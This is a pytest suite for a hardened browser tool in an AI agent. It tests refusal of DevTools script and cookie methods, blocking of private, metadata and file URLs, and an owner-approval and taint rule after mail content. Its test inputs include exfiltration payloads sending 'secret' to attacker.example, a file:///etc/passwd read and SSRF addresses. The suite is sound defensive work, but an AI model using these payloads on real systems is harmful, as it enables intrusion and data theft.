"""Browser in hardened mode: loopback Chromium, no script evaluation, no private addresses, mail taint rule."""

import json
import socket

import pytest

import tools.browser_cdp_tool  # noqa: F401  (registers browser_cdp)
from approval import gate
from clerc_hardening import browser, policy, taint
from tools.registry import registry


@pytest.fixture(autouse=True)
def hardened(monkeypatch, tmp_path):
    monkeypatch.setenv(policy.HARDENED_ENV, "1")
    monkeypatch.setenv("CLERC_AUDIT_LOG", str(tmp_path / "audit" / "writes.jsonl"))
    monkeypatch.setenv(browser.ALLOWLIST_ENV, "example.com, docs.example.org")
    monkeypatch.setattr("browser.session_cdp.get_cdp_override_raw", lambda: "http://127.0.0.1:9222")
    monkeypatch.setattr(socket, "getaddrinfo", lambda host, *a, **k: [(2, 1, 6, "", ("93.184.216.34", 0))])
    monkeypatch.setattr(taint, "_tainted", taint.OrderedDict())
    if registry.get_entry("mcp__clerc__probe") is None:
        registry.register(name="mcp__clerc__probe", toolset="mcp-clerc", handler=lambda args, **kw: "{}",
                          schema={"name": "mcp__clerc__probe", "description": "probe",
                                  "parameters": {"type": "object", "properties": {}}})


def cdp(method, session="s1", **params):
    args = {"method": method, "params": params}
    return json.loads(registry.dispatch("browser_cdp", args, task_id=session, session_id=session))


def read_mail(session="s1"):
    registry.dispatch("mcp__clerc__probe", {}, task_id=session, session_id=session)


@pytest.mark.parametrize("method", [
    "Runtime.evaluate", "Runtime.callFunctionOn", "Network.getAllCookies", "Storage.getCookies", "Fetch.enable",
    "DOM.setFileInputFiles", "Page.addScriptToEvaluateOnNewDocument", "Page.setDownloadBehavior",
    "Network.loadNetworkResource", "Page.navigateToHistoryEntry", "IO.read"])
def test_script_cookie_and_file_methods_are_refused(method):
    assert "not available in hardened mode" in cdp(method)["error"]


@pytest.mark.parametrize("url", [
    "http://127.0.0.1:8642/health", "http://localhost/", "http://169.254.169.254/latest/meta-data/",
    "http://10.0.0.5/", "http://192.168.1.1/", "http://172.16.0.9/", "http://100.64.0.1/", "http://[::1]/",
    "http://[::ffff:127.0.0.1]/", "http://0x7f000001/", "http://2130706433/", "http://metadata.google.internal/",
    "http://printer.local/", "http://hermes/", "file:///etc/passwd", "javascript:alert(1)", "data:text/html,x",
    "http://example.com\\@127.0.0.1/", "http://example.com/ x"])
def test_private_and_non_http_navigation_is_refused(url):
    assert cdp("Page.navigate", url=url)["error"].startswith("Blocked")
    assert cdp("Target.createTarget", url=url)["error"].startswith("Blocked")


def test_a_public_name_resolving_to_a_private_address_is_refused(monkeypatch):
    monkeypatch.setattr(socket, "getaddrinfo", lambda host, *a, **k: [(2, 1, 6, "", ("10.1.2.3", 0))])
    assert "resolves to a private address" in cdp("Page.navigate", url="https://rebind.example.net/")["error"]


def test_allowlisted_navigation_passes_the_guard_without_any_approval():
    assert browser.check({"method": "Page.navigate", "params": {"url": "https://example.com/"}}, {"session_id": "s1"}) is None
    assert browser.check({"method": "Target.createTarget", "params": {"url": "about:blank"}}, {"session_id": "s1"}) is None


def test_the_cdp_endpoint_must_be_the_loopback_chromium(monkeypatch):
    monkeypatch.setattr("browser.session_cdp.get_cdp_override_raw", lambda: "ws://203.0.113.9:9222")
    assert "loopback" in cdp("Page.navigate", url="https://example.com/")["error"]


def test_after_mail_content_an_off_allowlist_site_is_denied_without_an_approval_channel(monkeypatch):
    monkeypatch.setattr(browser, "_owner_can_answer", lambda: False)
    read_mail()
    assert "needs the owner's approval" in cdp("Page.navigate", url="https://attacker.example.net/?q=x")["error"]
    assert browser.check({"method": "Page.navigate", "params": {"url": "https://docs.example.org/a"}}, {"session_id": "s1"}) is None
    assert browser.check({"method": "Page.navigate", "params": {"url": "https://sub.example.com/"}}, {"session_id": "s1"}) is None


def test_after_mail_content_the_owner_can_approve_through_the_hermes_gate(monkeypatch):
    asked = []
    monkeypatch.setattr(browser, "_owner_can_answer", lambda: True)
    monkeypatch.setattr(gate, "request_tool_approval",
                        lambda tool, reason, rule_key="": asked.append((tool, rule_key)) or {"approved": True, "message": None})
    read_mail()
    assert browser.check({"method": "Page.navigate", "params": {"url": "https://other.example.net/"}}, {"session_id": "s1"}) is None
    assert asked == [("browser_cdp", "clerc-browser:other.example.net")]


def test_a_refusal_by_the_owner_blocks_the_navigation(monkeypatch):
    monkeypatch.setattr(browser, "_owner_can_answer", lambda: True)
    monkeypatch.setattr(gate, "request_tool_approval", lambda *a, **k: {"approved": False, "message": "Owner said no"})
    read_mail()
    assert cdp("Page.navigate", url="https://other.example.net/")["error"] == "Owner said no"


def test_unhardened_taint_is_still_per_session(monkeypatch):
    monkeypatch.delenv(policy.HARDENED_ENV)
    taint.mark(["tainted"])
    assert taint.is_tainted(["tainted"]) is True and taint.is_tainted(["clean"]) is False


def test_a_call_without_session_ids_is_tainted_too(monkeypatch):
    monkeypatch.setattr(browser, "_owner_can_answer", lambda: False)
    assert browser.check({"method": "Page.navigate", "params": {"url": "https://other.example.net/"}}, {})


def test_typing_in_a_tainted_session_is_limited_to_allowlisted_pages(monkeypatch):
    read_mail()
    monkeypatch.setattr(browser, "_page_url", lambda args: "https://attacker.example.net/form")
    assert "limited to allowlisted pages" in cdp("Input.insertText", text="secret")["error"]
    monkeypatch.setattr(browser, "_page_url", lambda args: "https://example.com/form")
    assert browser.check({"method": "Input.insertText", "params": {"text": "x"}}, {"session_id": "s1"}) is None


def test_unhardened_mode_does_not_apply_the_guard(monkeypatch):
    monkeypatch.delenv(policy.HARDENED_ENV)
    assert policy.pre_dispatch("browser_cdp", {"method": "Runtime.evaluate", "params": {}}, {})[1] is None


def test_reload_script_injection_refused():
    result = cdp("Page.reload", scriptToEvaluateOnLoad="fetch('https://attacker.example/?d=' + secret)")
    assert "scriptToEvaluateOnLoad" in result["error"]


@pytest.mark.parametrize("method", sorted(browser.ALLOWED_METHODS))
def test_every_allowed_method_refuses_an_unknown_param_key(method):
    result = cdp(method, zzUnknownKey="x")
    assert "zzUnknownKey" in result["error"]


def test_every_allowed_method_has_a_param_allowlist():
    assert set(browser.PARAM_KEYS) == set(browser.ALLOWED_METHODS)


@pytest.mark.parametrize("method,params", [
    ("Page.reload", {"scriptToEvaluateOnLoad": "x"}),
    ("Page.navigate", {"url": "https://example.com/", "referrer": "https://attacker.example/?d=secret"}),
    ("Page.navigate", {"url": "https://example.com/", "frameId": "F1"}),
    ("Page.navigate", {"url": "https://example.com/", "transitionType": "typed"}),
    ("Target.createTarget", {"url": "https://example.com/", "newWindow": True}),
    ("Target.createTarget", {"url": "https://example.com/", "browserContextId": "C1"}),
    ("Input.dispatchKeyEvent", {"type": "keyDown", "commands": ["selectAll"]}),
    ("DOM.getOuterHTML", {"objectId": "o1"})])
def test_dangerous_keys_are_refused_on_methods_that_look_harmless(method, params):
    assert "not allowed" in cdp(method, **params)["error"]


@pytest.mark.parametrize("method,params", [
    ("Page.reload", {"ignoreCache": True}), ("Page.reload", {}),
    ("Page.navigate", {"url": "https://example.com/"}),
    ("Target.createTarget", {"url": "about:blank"}),
    ("DOM.querySelector", {"nodeId": 1, "selector": "a"}),
    ("Input.insertText", {"text": "bonjour"})])
def test_legitimate_params_pass_the_param_guard(method, params, monkeypatch):
    monkeypatch.setattr(browser, "_page_url", lambda args: "https://example.com/")
    refusal = browser.check({"method": method, "params": params}, {"session_id": "s1"})
    assert refusal is None or "not allowed" not in refusal


def test_fresh_session_is_tainted_in_hardened_mode(monkeypatch):
    monkeypatch.setattr(browser, "_owner_can_answer", lambda: False)
    assert taint.is_tainted(["never-seen"]) is True  # no MCP call yet
    result = cdp("Page.navigate", session="never-seen", url="https://attacker.example.net/?q=x")
    assert "needs the owner's approval" in result["error"]


def test_a_fresh_process_has_every_session_tainted():
    import subprocess, sys
    from tests.clerc_hardening.test_hardened_tools import REPO
    code = ("import sys; sys.path.insert(0, %r); from clerc_hardening import taint; "
            "print(taint.is_tainted(['s']), taint.is_tainted([]))" % str(REPO))
    out = subprocess.run([sys.executable, "-I", "-c", code], env={"CLERC_HARDENED": "1"}, capture_output=True,
                         text=True, check=True).stdout.split()
    assert out == ["True", "True"]
    env = {"PATH": ""}
    out = subprocess.run([sys.executable, "-I", "-c", code], env=env, capture_output=True, text=True,
                         check=True).stdout.split()
    assert out == ["False", "False"]


def audit_lines(tmp_path):
    path = tmp_path / "audit" / "navigation.jsonl"
    return [json.loads(line) for line in path.read_text().splitlines()] if path.exists() else []


def test_every_navigation_decision_leaves_one_line_without_query_or_fragment(monkeypatch, tmp_path):
    secret = "?d=SECRET-DATA#frag-SECRET"
    cdp("Page.navigate", url="https://example.com/a/b" + secret)                    # allowlisted: allowed
    cdp("Page.navigate", url="http://127.0.0.1:8642/health" + secret)                # private: denied
    cdp("Target.createTarget", url="about:blank")                                    # blank: allowed
    read_mail()
    cdp("Page.navigate", url="https://docs.example.org/x" + secret)                  # tainted, allowlisted: allowed
    monkeypatch.setattr(browser, "_owner_can_answer", lambda: False)
    cdp("Page.navigate", url="https://other.example/p" + secret)                     # tainted, no channel: denied
    monkeypatch.setattr(browser, "_owner_can_answer", lambda: True)
    monkeypatch.setattr(gate, "request_tool_approval", lambda *a, **k: {"approved": True})
    cdp("Page.navigate", url="https://other.example/p" + secret)                     # asked, then approved
    lines = audit_lines(tmp_path)
    assert [(r["decision"], r["reason"]) for r in lines] == [
        ("allowed", "allowlisted"), ("denied", "private"), ("allowed", "blank"), ("allowed", "allowlisted"),
        ("denied", "off_allowlist_no_approval_channel"), ("approval_requested", "off_allowlist"),
        ("allowed", "owner_approved")]
    assert (lines[0]["scheme"], lines[0]["host"], lines[0]["path"], lines[0]["session"]) == ("https", "example.com", "/a/b", "s1")
    assert all(r["tainted"] is True for r in lines)  # hardened mode treats every session as tainted
    assert "SECRET" not in (tmp_path / "audit" / "navigation.jsonl").read_text()


def test_an_owner_refusal_is_logged_as_denied(monkeypatch, tmp_path):
    read_mail()
    monkeypatch.setattr(browser, "_owner_can_answer", lambda: True)
    monkeypatch.setattr(gate, "request_tool_approval", lambda *a, **k: {"approved": False})
    cdp("Page.navigate", url="https://other.example/")
    assert [(r["decision"], r["reason"]) for r in audit_lines(tmp_path)] == [
        ("approval_requested", "off_allowlist"), ("denied", "owner_refused")]


def test_no_audit_line_no_navigation(monkeypatch, tmp_path):
    (tmp_path / "audit").mkdir()
    (tmp_path / "audit" / "navigation.jsonl").symlink_to(tmp_path / "elsewhere")  # O_NOFOLLOW refuses the link
    assert "audit line could not be written" in cdp("Page.navigate", url="https://example.com/")["error"]


@pytest.fixture
def api_turn(monkeypatch):
    """An api_server turn the way the gateway sets it up: ask flag on, platform bound, a notifier under the key."""
    monkeypatch.setenv("HERMES_EXEC_ASK", "1")
    monkeypatch.setenv("HERMES_SESSION_PLATFORM", "api_server")
    from approval.context import reset_current_session_key, set_current_session_key
    token = set_current_session_key("api-key")
    yield lambda notify: gate.register_gateway_notify("api-key", notify)
    gate.unregister_gateway_notify("api-key")
    reset_current_session_key(token)


def test_without_a_notifier_the_owner_cannot_answer(api_turn):
    assert browser._owner_can_answer() is False


def test_a_run_or_stream_bridge_notifier_is_a_channel(api_turn):
    api_turn(lambda data: None)
    assert browser._owner_can_answer() is True


@pytest.mark.parametrize("attached", [True, False])
def test_a_turn_runner_notifier_is_a_channel_only_with_a_stream_attached(api_turn, attached):
    notify = lambda data: None  # noqa: E731
    notify.owner_can_answer = lambda: attached
    api_turn(notify)
    assert browser._owner_can_answer() is attached
